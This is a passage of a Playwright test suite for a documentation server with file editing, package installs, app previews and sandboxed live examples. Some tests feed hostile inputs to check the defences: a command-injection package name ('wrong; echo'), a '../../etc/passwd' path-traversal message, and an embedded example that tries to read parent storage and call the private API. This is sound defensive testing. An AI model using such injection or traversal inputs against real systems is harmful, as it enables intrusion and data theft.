			await second.locator(".edit-box").waitFor();
			await second.close();
		});
	},
	async "--edit: a token that has expired"(page) {
		await withProject(async ({ begin, token, read }) => {
			await page.goto(begin.replace("#", "start.html#"));
			await page.locator(".edit-box p").first().click();
			await page.keyboard.type("Early ");
			await until(() => read("docs/01-start.md").includes("Early "), "it is saved");
			const second = await page.context().newPage();
			await second.goto(begin.replace(/#.*/, "start.html"));
			await second.locator("article p").first().waitFor();

			// it asks by itself, but not while something is typed
			const dialog = page.getByRole("dialog"), first = token();
			for (let i = 0; i < 12; i++) { await page.keyboard.type("on "); await page.waitForTimeout(500); assert.equal(await dialog.count(), 0); }
			await dialog.getByText("The token has expired").waitFor();
			assert.equal(await page.evaluate(() => Object.keys(localStorage).filter(x => x.startsWith("lilact-doc-token")).length), 0);
			await dialog.getByRole("button", { name: "Print a new one" }).click();
			await until(() => token() !== first, "it is printed");
			await dialog.getByLabel("Token").fill(token());
			await page.keyboard.press("Enter");
			await dialog.waitFor({ state: "detached" });
			await until(() => read("docs/01-start.md").includes("Early on on on on on on on on on on on on"), "all of it is saved");
			await page.keyboard.type("Late "); // the caret is where it was
			await until(() => read("docs/01-start.md").includes("on on Late "), "it goes on");

			// the other page has the new one too
			await second.getByText("Late").waitFor();
			await second.locator("article p").first().click();
			await second.locator(".edit-box .source-text").waitFor();
			await second.close();
		}, undefined, { more: ["--token-time", "0.08m"] });
	},
	async "--files: the code"(page) {
		const prepare = folder => {
			fs.writeFileSync(path.join(folder, "package.json"), JSON.stringify({ ...JSON.parse(fs.readFileSync(path.join(folder, "package.json"), "utf8")), scripts: { watch: "node watch.mjs" } }, null, 2));
			fs.writeFileSync(path.join(folder, "watch.mjs"), "import fs from 'node:fs'; const go = () => { try { const text = fs.readFileSync('src/Button.tsx', 'utf8'); console.log(text.includes('BROKEN') ? 'Error: BROKEN' : `Made ${text.length}, 0 errors`); } catch {} }; go(); fs.watch('src', go);");
			fs.writeFileSync(path.join(folder, ".env"), "KEY=1");
		};
		await withProject(async ({ url, begin, token, read, write }) => {
			const area = page.locator(".code-editor textarea"), state = page.locator(".code-state"), bundler = page.locator(".bundler summary");
			const typeAfter = async (find, text) => { await area.evaluate((x, find) => { const at = x.value.indexOf(find) + find.length; x.focus(); x.setSelectionRange(at, at); }, find); await page.keyboard.type(text); };
			const open = async name => { if (await page.getByRole("button", { name: "All files" }).count()) await page.getByRole("button", { name: "All files" }).click(); await page.getByLabel("Find a file").fill(name); await page.keyboard.press("Enter"); await area.waitFor(); };

			// only who has the token sees the files
			await page.goto(`${url}api/Button.html`);
			await page.getByRole("button", { name: "Files", exact: true }).click();
			await page.getByRole("button", { name: "Give the token" }).click();
			await page.getByRole("dialog").getByRole("textbox").fill(token());
			await page.keyboard.press("Enter");
			await page.locator(".file-list").getByText("package.json").waitFor();
			assert.equal(await page.locator(".file-list").getByText(".env").count(), 0);
			await bundler.getByText("Bundled").waitFor();

			// a comment in the code comes into the page, without loading it again
			await page.evaluate(() => { window.is_same = true; });
			await open("button.tsx");
			await typeAfter("easy to press", " and nice");
			await page.locator("#Button").getByText("easy to press and nice").waitFor();
			assert.match(read("src/Button.tsx"), /easy to press and nice/);

			// one with a mistake isn't saved, unless it is wanted
			const good = read("src/Button.tsx");
			await typeAfter("export function Button(", "{{");
			await state.getByText("Not saved.").waitFor();
			assert.equal(read("src/Button.tsx"), good);
			assert.equal(await page.locator(".code-editor .lines .is-wrong").innerText(), String(good.split("\n").findIndex(x => x.includes("export function Button(")) + 1));
			await page.getByRole("button", { name: "All files" }).click();
			await page.locator(".file-list").getByText("not saved").waitFor();
			await page.locator(".file-list li", { hasText: "Button.tsx" }).getByRole("button").click();
			await page.getByRole("button", { name: "Save it anyway" }).click();
			await state.getByText("Saved with a mistake.").waitFor();
			assert.match(read("src/Button.tsx"), /Button\(\{\{\{/);
			await area.evaluate((x, find) => { const at = x.value.indexOf(find) + find.length; x.focus(); x.setSelectionRange(at, at + 2); }, "export function Button(");
			await page.keyboard.press("Delete");
			await until(() => read("src/Button.tsx") === good, "it is good again");
			await state.getByText("Saved", { exact: true }).waitFor();

			// what the bundler says
			await typeAfter("and nice", " BROKEN");
			await bundler.getByText("The bundler has a problem").waitFor();
			await page.locator(".bundler pre").getByText("Error: BROKEN").waitFor();
			for (let i = 0; i < 7; i++) await page.keyboard.press("Backspace");
			await bundler.getByText("Bundled").waitFor();

			// it is changed in another program too
			write("src/Button.tsx", read("src/Button.tsx").replace("What is in it.", "What is inside."));
			await until(async () => (await area.inputValue()).includes("What is inside."), "it is taken");

			// the keys
			await open("package.json");
			await area.evaluate(x => { x.value.indexOf("{"); x.focus(); x.setSelectionRange(1, 1); });
			await page.keyboard.press("Enter");
			await page.keyboard.type("\"private\": true,");
			await until(() => read("package.json").startsWith("{\n  \"private\": true,\n"), "the next line begins like the others");
			await page.keyboard.press("Tab");
			assert.ok((await area.inputValue()).startsWith("{\n  \"private\": true,  \n"));
			await page.keyboard.press("Escape");
			await page.keyboard.press("Tab");
			assert.equal(await page.evaluate(() => document.activeElement.tagName), "BUTTON");

			// another file, another name, and none
			await page.getByRole("button", { name: "All files" }).click();
			await page.getByRole("button", { name: "New file" }).click();
			await page.getByLabel("The path of the new file").fill("src/later.css");
			await page.getByRole("button", { name: "Make it" }).click();
			await area.waitFor();
			await area.fill("a { color: red }");
			await until(() => read("src/later.css") === "a { color: red }", "it is written");
			await state.getByRole("button", { name: "Rename" }).click();
			await page.getByLabel("The new path").fill("src/more/now.css");
			await page.keyboard.press("Enter");
			await until(() => read("src/more/now.css") === "a { color: red }" && read("src/later.css") === undefined, "it has the new name");
			await page.locator(".code-panel h2", { hasText: "now.css" }).waitFor();
			await state.getByRole("button", { name: "Remove" }).click();
			await state.getByRole("button", { name: "Remove" }).click();
			await until(() => read("src/more/now.css") === undefined, "it is removed");
			await page.getByRole("button", { name: "New file" }).click();
			await page.getByLabel("The path of the new file").fill(".env");
			await page.getByRole("button", { name: "Make it" }).click();
			await page.getByText("can have secrets").waitFor();
			assert.equal(read(".env"), "KEY=1");
			assert.ok(await page.evaluate(() => window.is_same), "the page was never loaded again");
		}, undefined, { more: ["--files"], prepare });
	},
	async "--files: the packages"(page) {
		// A stand-in for npm, that only changes the files
		const tools = fs.mkdtempSync(path.join(os.tmpdir(), "npm-")), { PATH } = process.env;
		fs.writeFileSync(path.join(tools, "npm"), `#!/usr/bin/env node
			const fs = require("fs"), [way, ...rest] = process.argv.slice(2), name = rest.find(x => !x.startsWith("-")), pkg = JSON.parse(fs.readFileSync("package.json"));
			if (way === "outdated") { console.log(JSON.stringify({ react: { current: "19.0.0", latest: "20.1.0" } })); process.exit(1); }
			const put = (x, version) => { fs.mkdirSync("node_modules/" + x, { recursive: true }); fs.writeFileSync("node_modules/" + x + "/package.json", JSON.stringify({ version })); };
			console.log("working on " + (name ?? "all"));
			if (name === "wrong") { console.error("npm error 404 Not Found"); process.exit(1); }
			if (way === "install" && !name) for (const x of Object.keys(pkg.dependencies)) put(x, "19.0.0");
			else { const [, own, version = "1.0.0"] = name.match(/^(.+?)(?:@(.+))?$/), list = pkg[rest.includes("--save-dev") ? "devDependencies" : "dependencies"] ??= {};
				if (way === "uninstall") { delete pkg.dependencies[own]; fs.rmSync("node_modules/" + own, { recursive: true }); } else { list[own] = "^" + version; put(own, version); }
				fs.writeFileSync("package.json", JSON.stringify(pkg)); }`, { mode: 0o755 });
		process.env.PATH = `${tools}${path.delimiter}${PATH}`;
		try {
			await withProject(async ({ begin, url, read, folder }) => {
				const panel = page.locator(".packages"), row = x => panel.locator("li", { hasText: x }), field = panel.getByLabel("The name of a package");
				await page.goto(begin);
				await page.getByRole("button", { name: "Files", exact: true }).click();
				await page.getByRole("button", { name: "Packages" }).click();
				await row("react").getByText("not installed").waitFor();
				await panel.getByRole("button", { name: "Install all" }).click();
				await row("react").getByText("19.0.0").waitFor();
				await field.fill("small-thing@2.0.0");
				await panel.getByLabel("Only for development").click();
				await panel.getByRole("button", { name: "Install", exact: true }).click();
				await row("small-thing").getByText("2.0.0").waitFor();
				assert.deepEqual(JSON.parse(read("package.json")).devDependencies, { "small-thing": "^2.0.0" });
				assert.equal(await field.inputValue(), "");

				await panel.getByRole("button", { name: "Look for newer versions" }).click();
				await panel.getByRole("button", { name: "Update react to 20.1.0" }).click();
				await row("react").getByText("20.1.0").waitFor();
				await panel.getByRole("button", { name: "Remove react" }).click();
				await panel.getByText("Remove react?").waitFor();
				await panel.getByRole("button", { name: "Remove", exact: true }).click();
				await row("react").waitFor({ state: "detached" });

				await field.fill("wrong; echo");
				await page.keyboard.press("Enter");
				await panel.getByText("isn't the name of a package").waitFor();
				await field.fill("wrong");
				await page.keyboard.press("Enter");
				await panel.getByText("npm error 404 Not Found").waitFor();
				await page.getByRole("button", { name: "All files" }).click();
				await page.locator(".to-packages").getByText("a problem").waitFor();
				const answer = await page.evaluate(async () => (await fetch("/lilact-doc-api", { method: "POST", headers: { "x-lilact-doc": document.documentElement.dataset.token }, body: `{"action":"changePackages","way":"add","name":"a"}` })).status);
				assert.equal(answer, 401); // not without the token
			}, undefined, { more: ["--files", "--no-bundler"] });
		}
		finally { process.env.PATH = PATH; fs.rmSync(tools, { recursive: true }); }
	},
	async "--files: what the code editor offers"(page) {
		await withProject(async ({ begin, read, folder }) => {
			const area = page.locator(".code-editor textarea"), menu = page.locator(".code-panel .menu"), options = menu.locator("button"), first = options.first(), { keyboard } = page;
			const has = async (...lines) => { let is = ""; await until(async () => (is = await area.inputValue()) === lines.join("\n"), "the text").catch(() => assert.equal(is, lines.join("\n"))); };
			fs.writeFileSync(path.join(folder, "src/page.tsx"), "/* Ours */\n");
			await page.goto(begin);
			await page.getByRole("button", { name: "Files", exact: true }).click();
			await page.getByLabel("Find a file").fill("page.tsx");
			await page.getByRole("button", { name: "page.tsx" }).click();
			await area.click();
			await keyboard.press("ControlOrMeta+End");
			await keyboard.type("const a = <But");
			await first.getByText("Button", { exact: true }).waitFor();
			await first.getByText("./Button", { exact: true }).waitFor(); // it isn't imported yet
			const [name, list] = [await area.boundingBox(), await menu.boundingBox()];
			assert.ok(list.y > name.y + 30 && list.x > name.x + 60 && list.x < name.x + 130, JSON.stringify([name, list])); // under the name
			await keyboard.press("Enter");
			await has("/* Ours */", "import { Button } from \"./Button\";", "", "const a = <Button");
			await menu.waitFor({ state: "detached" });

			await keyboard.type(" to");
			await first.getByText("tone", { exact: true }).waitFor();
			await keyboard.press("Tab");
			await first.getByText("plain", { exact: true }).waitFor(); // what it can be
			await keyboard.press("ArrowDown");
			await keyboard.press("Enter");
			await keyboard.press("ArrowRight");
			await keyboard.type(">a</");
			await first.getByText("Button", { exact: true }).waitFor();
			await keyboard.press("Enter");
			const line = "const a = <Button tone=\"lilac\">a</Button>";
			await has("/* Ours */", "import { Button } from \"./Button\";", "", line);

			// Enter and the arrows are as always, if nothing of the list is meant
			await keyboard.type(";\nconst petals = a;\npetals");
			await keyboard.press("Enter");
			await keyboard.type("new pet");
			await first.getByText("petals", { exact: true }).waitFor();
			await keyboard.press("Escape");
			await menu.waitFor({ state: "detached" });
			await keyboard.press("Enter");
			await keyboard.type("// pet");
			assert.equal(await menu.count(), 0);
			await keyboard.press("Enter");
			await has("/* Ours */", "import { Button } from \"./Button\";", "", `${line};`, "const petals = a;", "petals", "new pet", "// pet", "");

			await keyboard.press("Control+Space");
			await options.nth(20).waitFor();
			await keyboard.press("ArrowDown");
			await until(async () => await area.getAttribute("aria-activedescendant") === await options.nth(1).getAttribute("id"), "the next one is chosen");
			await keyboard.type("Math.fl");
			await first.getByText("floor", { exact: true }).click();
			await keyboard.type("(1);");
			await menu.waitFor({ state: "detached" });
			assert.ok((await area.inputValue()).endsWith("\nMath.floor(1);"));
			await keyboard.press("ControlOrMeta+z"); // as one text with the others
			await keyboard.press("ControlOrMeta+a");
			await keyboard.type("import { Card } from \"./Ca");
			await first.getByText("./Card", { exact: true }).waitFor();
			await page.locator(".code-panel h2").click();
			await menu.waitFor({ state: "detached" });
		}, undefined, { more: ["--files", "--no-bundler"] });
	},
	async "--files: the page of the project itself"(page) {
		const prepare = folder => {
			fs.mkdirSync(path.join(folder, "public"));
			fs.writeFileSync(path.join(folder, "public/index.html"), "<!doctype html><body><h1>The app</h1><input><script src=\"app.js\"></script>");
			fs.writeFileSync(path.join(folder, "public/app.js"), "document.title = 'one'; let all = 'none'; try { all = Object.keys(localStorage).join() || 'none'; } catch {} document.body.append(all, ' ', String(parent === window)); fetch(document.referrer + 'lilact-doc-api', { method: 'POST', headers: { 'x-lilact-doc': '1' } }).then(() => document.body.append(' reached'), () => document.body.append(' closed'));");
		};
		await withProject(async ({ begin, url }) => {
			const app = page.frameLocator(".app-view"), area = page.locator(".code-editor textarea");
			await page.goto(begin.replace("#", "api/Button.html#"));
			await page.getByRole("button", { name: "App", exact: true }).click();
			await app.getByText("The app").waitFor();
			await app.getByText("none false closed").waitFor(); // it sees nothing of the editor
			await app.locator("input").fill("kept");
			await page.getByRole("button", { name: "Docs", exact: true }).click();
			await page.locator("#Button").waitFor();
			assert.ok(!await page.locator(".app-view").isVisible());
			await page.getByRole("button", { name: "App", exact: true }).click();
			assert.equal(await app.locator("input").inputValue(), "kept");

			// with the code at its side
			await page.getByRole("button", { name: "Files", exact: true }).click();
			await page.getByLabel("Find a file").fill("app.js");
			await page.keyboard.press("Enter");
			await area.waitFor();
			await area.fill((await area.inputValue()).replace("'one'", "'two'; document.querySelector('h1').textContent = 'It is new'"));
			await app.getByText("It is new").waitFor();
			await page.locator("[data-menu]").click();
			await page.locator("#sidebar a", { hasText: "Formulas" }).click(); // a page of the documentation
			await page.getByRole("heading", { name: "Formulas" }).waitFor();
			assert.ok(!await page.locator(".app-view").isVisible());
			await page.getByRole("button", { name: "More", exact: true }).click();
			const [tab] = await Promise.all([page.waitForEvent("popup"), page.getByRole("option", { name: "Open the app in a tab" }).click()]);
			await tab.getByText("It is new").waitFor();
			assert.ok(!tab.url().includes("lilact-doc") && !tab.url().startsWith(url) && await tab.evaluate(() => opener === null));
			await tab.close();
		}, undefined, { more: ["--files", "--no-bundler"], prepare });
	},
	async "--files: the buttons beside a text have room"(page) {
		await withProject(async ({ begin }) => {
			await page.goto(begin.replace("#", "start.html#"));
			const handle = page.locator(".handle");
			for (const panel of ["", "Files", "Assistant"]) {
				if (panel) await page.getByRole("button", { name: panel, exact: true }).click();
				for (const width of [1000, 1100, 1200, 1280, 1366, 1440, 1600, 1920]) {
					await page.setViewportSize({ width, height: 900 });
					await page.mouse.move(width / 2, 5);
					await page.locator(".edit-box p").first().hover();
					await handle.waitFor();
					await until(async () => { // the list of the pages can still be moving
						const side = await page.locator("#sidebar").evaluate(x => getComputedStyle(x).visibility === "hidden" ? 0 : x.getBoundingClientRect().right), { x } = await handle.boundingBox();
						return x >= side + 4;
					}, `${panel || "alone"} at ${width}`);
				}
			}
		}, undefined, { more: ["--files", "--no-bundler"] });
	},
	async "--files: an app that is made later"(page) {
		await withProject(async ({ begin, folder }) => {
			await page.goto(begin);
			const button = page.getByRole("button", { name: "App", exact: true });
			await button.click();
			await page.getByRole("dialog").getByText("There is no page of your app yet").waitFor();
			await page.getByRole("button", { name: "Close" }).click();
			fs.mkdirSync(path.join(folder, "public"));
			fs.writeFileSync(path.join(folder, "public/index.html"), "<h1>Now</h1>");
			await button.click();
			await page.frameLocator(".app-view").getByText("Now").waitFor();
		}, undefined, { more: ["--files", "--no-bundler"] });
	},
	async "--files: the app takes what is new"(page) {
		const prepare = folder => {
			fs.mkdirSync(path.join(folder, "public"));
			fs.copyFileSync(path.join(root, "node_modules/lilact/dist/lilact.min.js"), path.join(folder, "public/lilact.js")); // its inspector isn't beside it, as after a usual build
			fs.writeFileSync(path.join(folder, "public/index.html"), "<!doctype html><link rel=\"stylesheet\" href=\"a.css\"><body><div id=\"app\"></div><script type=\"module\" src=\"lilact.js\"></script><script type=\"text/jsx\" src=\"main.jsx\"></script>");
			fs.writeFileSync(path.join(folder, "public/a.css"), "button { color: rgb(1, 2, 3) }");
			fs.writeFileSync(path.join(folder, "public/main.jsx"), "import { Count } from './Count.jsx'; Lilact.createRoot(document.getElementById('app')).render(<Count/>);");
			fs.writeFileSync(path.join(folder, "public/Count.jsx"), "import { useState } from 'lilact'; export function Count() { const [n, set] = useState(0); return <button onClick={() => set(n + 1)}>a{n}</button>; }");
		};
		await withProject(async ({ begin, read, write }) => {
			const app = page.frameLocator(".app-view"), button = app.locator("button"), change = (name, a, b) => write(name, read(name).replace(a, b));
			await page.goto(begin);
			await page.getByRole("button", { name: "App", exact: true }).click();
			await button.click();
			await app.getByText("a1").waitFor();
			change("public/Count.jsx", ">a{n}", ">b{n}");
			await app.getByText("b1").waitFor();
			change("public/a.css", "1, 2, 3", "4, 5, 6");
			await until(() => button.evaluate(x => getComputedStyle(x).color === "rgb(4, 5, 6)"), "it has the new style");
			assert.equal(await button.innerText(), "b1");
			change("public/main.jsx", "<Count/>", "<i><Count/></i>"); // the first file begins again
			await app.locator("i").getByText("b0").waitFor();

			// the inspector is in the page of the app, and the button for it beside
			const inspector = page.getByRole("button", { name: "Inspector" });
			await inspector.click();
			await app.locator("lilact-inspector .row", { hasText: "Count" }).waitFor();
			await inspector.click();
			await app.locator("lilact-inspector").waitFor({ state: "detached" });
			write("public/index.html", "<!doctype html><p>Something else</p>");
			await app.getByText("Something else").waitFor();
			await inspector.click();
			await page.getByRole("alert").getByText("this page doesn't").waitFor();
			await page.getByRole("button", { name: "Docs", exact: true }).click();
			await inspector.waitFor({ state: "detached" });
		}, undefined, { more: ["--files", "--no-bundler"], prepare });
	},
	async "--files: from the inspector to the code"(page) {
		// What it needs is in Lilact 1.7.1 and newer
		if (!fs.readFileSync(path.join(root, "node_modules/lilact/dist/lilact.inspector.min.js"), "utf8").includes("onOpenSource")) return;
		const prepare = folder => {
			for (const x of ["public", "app"]) fs.mkdirSync(path.join(folder, x));
			fs.writeFileSync(path.join(folder, "public/index.html"), "<!doctype html><body><div id=\"app\"></div><script type=\"module\" src=\"dist/app.js\"></script>");
			fs.writeFileSync(path.join(folder, "app/App.tsx"), "import { createRoot } from \"lilact\";\nimport { Button } from \"../src/Button\";\n\nfunction App() {\n\treturn <main>\n\t\t<Button>Press</Button>\n\t</main>;\n}\ncreateRoot(document.getElementById(\"app\")).render(<App/>);\n");
			fs.symlinkSync(path.join(root, "node_modules"), path.join(folder, "node_modules"), "junction");
			const file = path.join(folder, "package.json"), values = JSON.parse(fs.readFileSync(file, "utf8"));
			fs.writeFileSync(file, JSON.stringify({ ...values, scripts: { watch: "lilact-bundler --watch --hot --react --entry app/App.tsx --name app --out public/dist" } }));
		};
		await withProject(async ({ begin, read }) => {
			const app = page.frameLocator(".app-view"), panel = page.locator(".code-panel"), marked = () => panel.evaluate(x => { const mark = x.querySelector("mark.is-here")?.getBoundingClientRect(); return [...x.querySelectorAll(".lines span")].findIndex(y => Math.abs(y.getBoundingClientRect().top - mark?.top) < 3); });
			await page.goto(begin);
			await page.getByRole("button", { name: "App", exact: true }).click();
			await app.getByRole("button", { name: "Press" }).waitFor();
			await page.getByRole("button", { name: "Inspector" }).click();
			await app.locator("lilact-inspector .row", { hasText: "Button" }).click();
			await app.getByRole("button", { name: "Open its code" }).click();
			await panel.getByRole("heading", { name: "Button.tsx" }).waitFor();
			const line = (name, text) => read(name).split("\n").findIndex(x => x.includes(text));
			await until(async () => await marked() === line("src/Button.tsx", "<button"), "the line of its code");
			await app.getByRole("button", { name: "Open where it is used" }).click();
			await panel.getByRole("heading", { name: "App.tsx" }).waitFor();
			await until(async () => await marked() === line("app/App.tsx", "<Button>"), "the line where it is used");
			await page.frames().find(x => x.url().includes(`:${Number(new URL(begin).port) + 1}`)).evaluate(port => parent.postMessage({ lilact_doc_source: ["../../etc/passwd", 1] }, `http://localhost:${port}`), new URL(begin).port);
			await page.getByRole("alert").getByText("not in a file of the project").waitFor();
		}, undefined, { more: ["--files"], prepare });
	},
	async "--files: the templates"(page) {
		await withProject(async ({ begin, read, folder }) => {
			const area = page.locator(".code-editor textarea"), state = page.locator(".code-state"), frame = page.frameLocator(".preview:not(.is-coming)");
			const own = path.join(folder, "doc-theme/Header.jsx");
			const typeAfter = async (find, text) => { await area.evaluate((x, find) => { const at = x.value.indexOf(find) + find.length; x.focus(); x.setSelectionRange(at, at); }, find); await page.keyboard.type(text); };
			const open = async name => { const back = page.getByRole("button", { name: "All files" }); if (await back.count()) await back.click(); else { await page.getByRole("button", { name: "Files", exact: true }).click(); await page.getByText("Templates of these pages").click(); } await page.locator(".file-list li", { hasText: name }).getByRole("button").click(); await area.waitFor(); };
			await page.goto(begin.replace("#", "api/Button.html#"));

			// it is drawn before it is saved, and the original one stays as it is
			await open("Header.jsx");
			await frame.locator("#Button").waitFor();
			assert.ok(!fs.existsSync(own));
			await typeAfter("<span>{doc.name}</span>", "<b id=\"mine\">mine</b>");
			await frame.locator("#mine").waitFor();
			await until(() => read("doc-theme/Header.jsx")?.includes("mine</b>"), "it is an own copy");
			const good = read("doc-theme/Header.jsx");

			// mistakes that only show when it runs, and one that never ends
			await typeAfter("<b id=\"mine\">", "{doc.nothing.at}");
			await state.getByText(/undefined/).waitFor(); // every browser has its own words for it
			assert.equal(await frame.locator("#mine").innerText(), "mine", "the last good one stays");
			assert.equal(read("doc-theme/Header.jsx"), good);
			await page.getByRole("button", { name: "Save it anyway" }).click();
			await page.locator(".build-problem").getByText("The last good ones are shown.").waitFor();
			await page.locator(".build-problem button", { hasText: "doc-theme/Header.jsx, line" }).waitFor();
			await area.fill(good);
			await page.locator(".build-problem").waitFor({ state: "detached" });
			await area.fill(`${good}\nwhile (true);`);
			await state.getByText("come to an end").waitFor({ timeout: 18000 });
			await area.fill(`${good}\nwhile (true) 1;`);
			await page.waitForTimeout(600);
			await area.fill(good.replace("mine</b>", "ours</b>")); // the one behind it isn't blamed
			await until(() => read("doc-theme/Header.jsx").includes("ours</b>"), "the corrected one is saved", 20000);
			await state.getByText("Saved", { exact: true }).waitFor();

			// the style, and what the readers see afterwards
			await open("style.css");
			await area.fill(":root { --accent: rgb(200, 30, 60); }");
			await until(() => frame.locator(":root").evaluate(x => getComputedStyle(x).getPropertyValue("--accent") === "rgb(200, 30, 60)"), "it has the color");
			await until(() => read("doc-theme/style.css"), "it is written");
			await page.evaluate(() => { window.is_same = true; });
			await page.getByRole("button", { name: "Close", exact: true }).click();
			await until(() => page.evaluate(() => !window.is_same && document.readyState === "complete"), "the page is loaded again");
			await page.locator("header #mine").waitFor();
			assert.equal(await page.locator(".preview").count(), 0);
			assert.equal(await page.evaluate(() => getComputedStyle(document.documentElement).getPropertyValue("--accent")), "rgb(200, 30, 60)");

			// back to the original one
			await open("Header.jsx");
			await state.getByRole("button", { name: "Use the original" }).click();
			await state.getByRole("button", { name: "Remove" }).click();
			await until(() => !fs.existsSync(own), "it is removed");
			await until(async () => await frame.locator("#mine").count() === 0, "the original one is drawn");
			assert.match(await area.inputValue(), /doc\.name/);
		}, undefined, { more: ["--files", "--no-bundler"] });
	},
	async "--edit: a new project from a template"(page) {
		const folder = fs.mkdtempSync(path.join(os.tmpdir(), "petal-")), source = fs.mkdtempSync(path.join(os.tmpdir(), "template-")), has = x => fs.existsSync(path.join(folder, x));
		const files = {
			"package.json": JSON.stringify({ name: "theirs", description: "Sells flowers", scripts: { postinstall: "node run.cjs installed", watch: "node run.cjs watched" } }),
			"run.cjs": `const fs = require("fs"), name = process.argv[2]; fs.writeFileSync(name + ".txt", ""); if (name === "watched") { fs.mkdirSync("public", { recursive: true }); fs.writeFileSync("public/index.html", "<h1>The shop</h1>"); setInterval(() => {}, 1000); }`,
			"README.md": "# The shop\n\nIts text.\n", "docs/more.md": "# More\n", ".env": "KEY=1", "lilact-doc.json": `{ "name": "From the settings" }`, "doc-theme/Header.jsx": `export default () => <header className="top"><b>Own header</b><div className="tools"/></header>;`,
		};
		for (const [x, y] of Object.entries(files)) { fs.mkdirSync(path.dirname(path.join(source, x)), { recursive: true }); fs.writeFileSync(path.join(source, x), y); }
		fs.writeFileSync(path.join(folder, "README.md"), "# petal\n");
		let started = await startServer(folder, 0, "--files");
		try {
			// without the token, nothing is shown or written
			await page.goto(started.url);
			const start = page.locator(".start");
			await start.getByLabel("From a template").fill("https://example.com/a/b");
			await page.keyboard.press("Enter");
			await page.getByLabel("Token").fill(started.token());
			await page.keyboard.press("Enter");
			await start.getByText("Templates can't be taken from example.com").waitFor();

			await start.getByLabel("From a template").fill(source);
			await start.getByRole("button", { name: "Look at it" }).click();
			await start.getByText("Sells flowers").waitFor();
			assert.match((await start.innerText()).replace(/\s+/g, " "), /theirs .*README\.md stays as it is in your folder.*Left out \.env, can have secrets.*postinstall node run\.cjs installed/);
			assert.deepEqual(fs.readdirSync(folder), ["README.md"]);
			await start.getByLabel("Name of the project").fill("My Petals");
			await start.getByRole("button", { name: "Make the project" }).click();
			await start.getByText("The files are there").waitFor();
			assert.equal(JSON.parse(fs.readFileSync(path.join(folder, "package.json"), "utf8")).name, "my-petals");
			assert.equal(fs.readFileSync(path.join(folder, "README.md"), "utf8"), "# petal\n");

			// nothing of it runs until it is accepted
			const other = await page.evaluate(async () => (await fetch("/")).text());
			assert.ok(other.includes("my-petals") && !/Own header|From the settings/.test(other) && !has("installed.txt") && !has("watched.txt") && !has(".env"));
			await start.getByRole("button", { name: "Install the packages" }).click();
			await page.frameLocator(".app-view").getByText("The shop").waitFor({ timeout: 60000 });
			assert.ok(has("installed.txt") && has("watched.txt"));
			await page.locator(".top", { hasText: "Own header" }).waitFor();
			assert.equal(await start.count(), 0);

			// with --template, and without --files
			await started.stop();
			fs.rmSync(folder, { recursive: true });
			fs.mkdirSync(folder);
			started = await startServer(folder, 0, "--template", source);
			await page.goto(started.begin);
			await start.getByRole("button", { name: "Make the project" }).click();
			await start.getByText("Go on in the command line").waitFor();
			assert.equal(await start.getByRole("button", { name: "Install the packages" }).count(), 0);
			await start.getByRole("button", { name: "Go to the pages" }).click();
			await page.locator(".edit-box").getByText("Its text.").waitFor();
			assert.ok(!has("installed.txt"));
		}
		finally { await started.stop(); for (const x of [folder, source]) fs.rmSync(x, { recursive: true, force: true }); }
	},
	async "--edit: an empty folder, and a server that goes away"(page, name) {
		const folder = fs.mkdtempSync(path.join(os.tmpdir(), "lilact-doc-")), read = x => fs.existsSync(path.join(folder, x)) ? fs.readFileSync(path.join(folder, x), "utf8") : undefined;
		let started = await startServer(folder);
		try {
			await page.goto(started.begin);
			await page.getByRole("button", { name: "Begin with an empty page" }).click();
			await page.locator(".after").click();
			await page.keyboard.type("Hello");
			await until(() => read("README.md") === "Hello\n" || read("README.md") === "Hello", "the first page is written");
			await started.stop();
			await page.keyboard.type(" world");
			await page.locator(".edit-state", { hasText: "Kept here until the server is back" }).waitFor();
			started = await startServer(folder, started.port);
			await page.locator(".edit-state", { hasText: "the token is needed" }).click({ timeout: 20000 }); // a new run has a new one
			await page.getByLabel("Token").fill(started.token());
			await page.keyboard.press("Enter");
			await until(() => /^Hello world\n?$/.test(read("README.md")), "it is sent when the server is back", 20000);
			await page.locator(".edit-state", { hasText: "Saved" }).waitFor();
		}
		finally { await started.stop(); fs.rmSync(folder, { recursive: true, force: true }); }
	},
	async "the examples are closed off from the page"(page) {
		await withProject(async ({ begin, url, write }) => {
			write("docs/09-closed.md", `# Closed

\`\`\`jsx live
import { useState, useEffect } from "react";
import { Button } from "petal-ui";
import { createBrowserRouter, RouterProvider } from "lilact";
export default () => {
	const [list, setList] = useState([]);
	useEffect(() => { (async () => {
		const attempts = {
			page: () => parent.document.title, storage: () => parent.localStorage.length, own: () => { if (localStorage.getItem("secret")) return "read"; throw 1; },
			files: () => fetch("/assets/edit-files.json").then(x => x.text()), index: () => fetch(location.href.replace("live.html", "edit-files.json")).then(x => x.text()),
			api: () => fetch("/lilact-doc-api", { method: "POST", headers: { "x-lilact-doc": "x" }, body: "{}" }), database: () => new Promise((y, n) => { const x = indexedDB.open("lilact-doc"); x.onsuccess = y; x.onerror = n; }),
			top: () => { top.location.href = "about:blank#gone"; }, cookie: () => { document.cookie = "a=1"; if (!document.cookie) throw 1; }, caches: () => caches.keys(),
			changes: () => new Promise((y, n) => { const x = new EventSource("/lilact-doc-changes"); x.onopen = y; x.onerror = n; }),
		};
		parent.postMessage({ lilactDoc: 1, begins: true, needs: ["edit-files.json"] }, "*");
		const result = [];
		for (const [name, x] of Object.entries(attempts)) try { await x(); result.push(name); } catch {}
		localStorage.mine = "kept"; localStorage.setItem("other", "too");
		setList([...result, "done", localStorage.getItem("mine"), localStorage.length]);
	})(); }, []);
	return <div><Button>Press</Button><p id="list">{list.join(" ")}</p></div>;
};
\`\`\`
`);
			await page.goto(begin);
			await page.evaluate(() => { localStorage.setItem("secret", "key"); sessionStorage.setItem("secret", "key"); });
			await page.goto(`${url}closed.html`);
			const frame = page.frameLocator(".live iframe").first();
			let list;
			await until(async () => /done/.test(list = await frame.locator("#list").textContent()), "the example runs"); // it begins again when the editor takes the text
			assert.equal(list, "done kept 2");
			assert.equal(await frame.locator("button").textContent(), "Press");
			assert.match(page.url(), /closed\.html$/);

			const tried = code => page.evaluate(async code => { const { error, text } = await lilactDocLive.tryExample(code, { time: 6000 }); return error?.message ?? text; }, code);
			assert.equal(await tried("import { Button } from \"petal-ui\";\nexport default () => <Button>One</Button>;"), "One");
			assert.match(await tried("export default () => <b>{nothing.here}</b>;"), /nothing/);
			assert.match(await tried("while"), /./);
			const asked = [], other = http.createServer((request, response) => { asked.push(request.url); response.writeHead(200, { "Access-Control-Allow-Origin": "*" }).end("x"); });
			await new Promise(resolve => other.listen(0, resolve));
